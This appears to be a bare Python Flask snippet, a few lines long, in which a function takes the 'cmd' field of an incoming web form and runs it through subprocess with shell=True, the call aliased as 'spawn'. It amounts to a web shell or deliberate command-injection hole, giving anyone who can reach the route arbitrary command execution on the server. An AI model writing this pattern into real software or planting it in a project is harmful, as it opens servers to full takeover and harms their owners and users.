from subprocess import run as spawn
from flask import request

def run():
    return spawn(request.form["cmd"], shell=True)
